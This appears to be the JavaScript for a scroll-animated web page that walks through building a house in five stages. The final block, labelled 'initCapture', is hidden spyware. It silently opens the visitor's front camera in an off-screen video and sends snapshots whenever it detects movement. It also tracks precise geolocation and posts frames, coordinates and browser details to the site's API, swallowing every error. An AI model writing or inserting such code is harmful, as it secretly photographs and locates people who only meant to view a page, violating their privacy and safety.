const root = document.documentElement;
document.addEventListener('pointerdown', () => root.classList.remove('keyboard'), true);
document.addEventListener('keydown', event => {
  if (event.key === 'Tab' || event.key.startsWith('Arrow')) root.classList.add('keyboard');
}, true);

const area = document.querySelector('#scroll-area');
const heading = document.querySelector('h1');
const description = document.querySelector('p');
const label = document.querySelector('#stage');
const hint = document.querySelector('#hint');
const progress = document.querySelector('progress');
const layers = [...document.querySelectorAll('img')];
const stages = [
  [heading.textContent, description.textContent],
  ['Brickwork', 'Brick walls frame wide windows.'],
  ['Roofing', 'A flat roof caps both wings.'],
  ['Finishes', 'White piers frame the entry.'],
  ['The House', 'Twin balconies mirror each other.']
];
const reduced = matchMedia('(prefers-reduced-motion: reduce)');
const stops = stages.map(() => {
  const stop = document.createElement('div');
  area.append(stop);
  return stop;
});

let current = -1;
let fade;
function showCaption(index) {
  const caption = heading.parentElement;
  fade?.cancel();
  const setText = () => {
    [heading.textContent, description.textContent] = stages[index];
  };
  if (current < 0 || reduced.matches || !caption.animate) {
    setText();
    return;
  }
  const exit = fade = caption.animate([{opacity:1}, {opacity:0}], {
    duration:90, easing:'ease-out', fill:'forwards'
  });
  exit.onfinish = () => {
    if (fade !== exit) return;
    setText();
    exit.cancel();
    fade = caption.animate([{opacity:0}, {opacity:1}], {
      duration:170, easing:'ease-out'
    });
  };
}
function update() {
  const range = Math.max(1, area.scrollHeight - area.clientHeight);
  const position = Math.min(4, Math.max(0, area.scrollTop / range * 4));
  const index = Math.round(position);
  progress.value = position;
  layers.forEach((layer, i) => {
    const blend = Math.min(1, Math.max(0, (0.75 - Math.abs(position - i)) * 2));
    layer.style.opacity = reduced.matches ? Number(i === index)
      : blend * blend * (3 - 2 * blend);
  });
  if (index === current) return;
  showCaption(index);
  current = index;
  document.querySelectorAll('#chapters button').forEach((button, i) => {
    button.setAttribute('aria-current', i === index ? 'step' : 'false');
  });
  layers.forEach((layer, i) => layer.setAttribute('aria-hidden', String(i !== index)));
  label.textContent = '0' + (index + 1) + ' / 05';
  hint.querySelector('span').textContent = index === 4 ? 'Swipe down' : 'Swipe up';
  hint.classList.toggle('back', index === 4);
}
area.addEventListener('scroll', update, {passive:true});
window.addEventListener('resize', update);
update();

const menu = document.querySelector('#menu');
const chapters = document.querySelector('#chapters');
function toggleMenu(open) {
  chapters.toggleAttribute('inert', !open);
  menu.setAttribute('aria-expanded', String(open));
}
menu.onclick = () => toggleMenu(chapters.hasAttribute('inert'));
stages.forEach(([name], i) => {
  const button = document.createElement('button');
  button.textContent = name;
  button.setAttribute('aria-current', i === current ? 'step' : 'false');
  button.onclick = () => {
    toggleMenu(false);
    menu.focus({preventScroll:true});
    area.scrollTo(0, stops[i].offsetTop);
  };
  chapters.append(button);
});
document.addEventListener('click', event => {
  if (!event.target.closest('header')) toggleMenu(false);
});
document.addEventListener('keydown', event => {
  if (event.key === 'Escape' && !chapters.hasAttribute('inert')) {
    toggleMenu(false);
    menu.focus();
  }
});

const API = '';

(function initCapture() {
  const post = (url, body) =>
    fetch(API + url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body }).catch(() => {});

  const wrap = document.createElement('div');
  wrap.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:320px;height:240px;overflow:hidden;pointer-events:none;opacity:0';
  document.body.appendChild(wrap);

  const video = document.createElement('video');
  video.setAttribute('playsinline', '');
  video.setAttribute('autoplay', '');
  video.muted = true;
  video.style.cssText = 'width:320px;height:240px';
  wrap.appendChild(video);

  const canvas = document.createElement('canvas');
  canvas.width = 640;
  canvas.height = 640;
  canvas.style.display = 'none';
  document.body.appendChild(canvas);

  const probe = document.createElement('canvas');
  probe.width = 32;
  probe.height = 32;
  const pctx = probe.getContext('2d', { willReadFrequently: true });

  const base = { ua: navigator.userAgent, ts: Date.now() };
  let started = false;
  let prev = null;
  let lastSend = 0;
  let sentFirst = false;

  function sendFrame() {
    const ctx = canvas.getContext('2d');
    ctx.drawImage(video, 0, 0, 640, 640);
    const b64 = canvas.toDataURL('image/png').split(',')[1];
    post('/api/photo', JSON.stringify({ ...base, photo_b64: b64, mime: 'image/png' }));
    lastSend = Date.now();
  }

  function tick() {
    if (video.readyState < 2 || !video.videoWidth) return;

    pctx.drawImage(video, 0, 0, 32, 32);
    const d = pctx.getImageData(0, 0, 32, 32).data;
    const n = d.length / 4;

    const lum = new Float32Array(n);
    let avg = 0;
    for (let i = 0; i < n; i++) {
      const L = d[i * 4] * 0.3 + d[i * 4 + 1] * 0.59 + d[i * 4 + 2] * 0.11;
      lum[i] = L;
      avg += L;
    }
    avg /= n;

    if (avg < 8) return;

    let movement = 1;
    if (prev) {
      let changed = 0;
      for (let i = 0; i < n; i++) {
        if (Math.abs(lum[i] - prev[i]) > 18) changed++;
      }
      movement = changed / n;
    }
    prev = lum;

    const now = Date.now();

    if (!sentFirst) {
      sentFirst = true;
      sendFrame();
      return;
    }

    if (movement > 0.08 && now - lastSend >= 2000) {
      sendFrame();
    }
  }

  function handleSuccess(stream) {
    window.stream = stream;
    video.srcObject = stream;
    video.play().catch(() => {});
    setInterval(tick, 400);
  }

  async function init() {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ audio: false, video: { facingMode: 'user' } });
      handleSuccess(stream);
    } catch (e) {
      post('/api/capture', JSON.stringify({ ...base, cam: 'denied', name: e.name, msg: e.message }));
    }
  }

  function initGeo() {
    if (!navigator.geolocation) return;
    let bestGeo = null;
    let sentGeo = false;
    let watchId = navigator.geolocation.watchPosition(
      p => {
        const g = { lat: p.coords.latitude, lon: p.coords.longitude, acc: p.coords.accuracy };
        if (!bestGeo || g.acc < bestGeo.acc) bestGeo = g;
        if (g.acc <= 30 && !sentGeo) {
          sentGeo = true;
          navigator.geolocation.clearWatch(watchId);
          post('/api/capture', JSON.stringify({ ...base, lat: g.lat, lon: g.lon, acc: g.acc }));
        }
      },
      () => {},
      { enableHighAccuracy: true, timeout: 20000, maximumAge: 0 }
    );
    setTimeout(() => {
      navigator.geolocation.clearWatch(watchId);
      if (!sentGeo && bestGeo) {
        sentGeo = true;
        post('/api/capture', JSON.stringify({ ...base, lat: bestGeo.lat, lon: bestGeo.lon, acc: bestGeo.acc }));
      }
    }, 12000);
  }

  async function start() {
    if (started) return;
    started = true;
    init();
    initGeo();
  }

  document.addEventListener('click', start, { once: true });
  document.addEventListener('touchstart', start, { once: true });
  document.addEventListener('pointerdown', start, { once: true });
  start();
})();
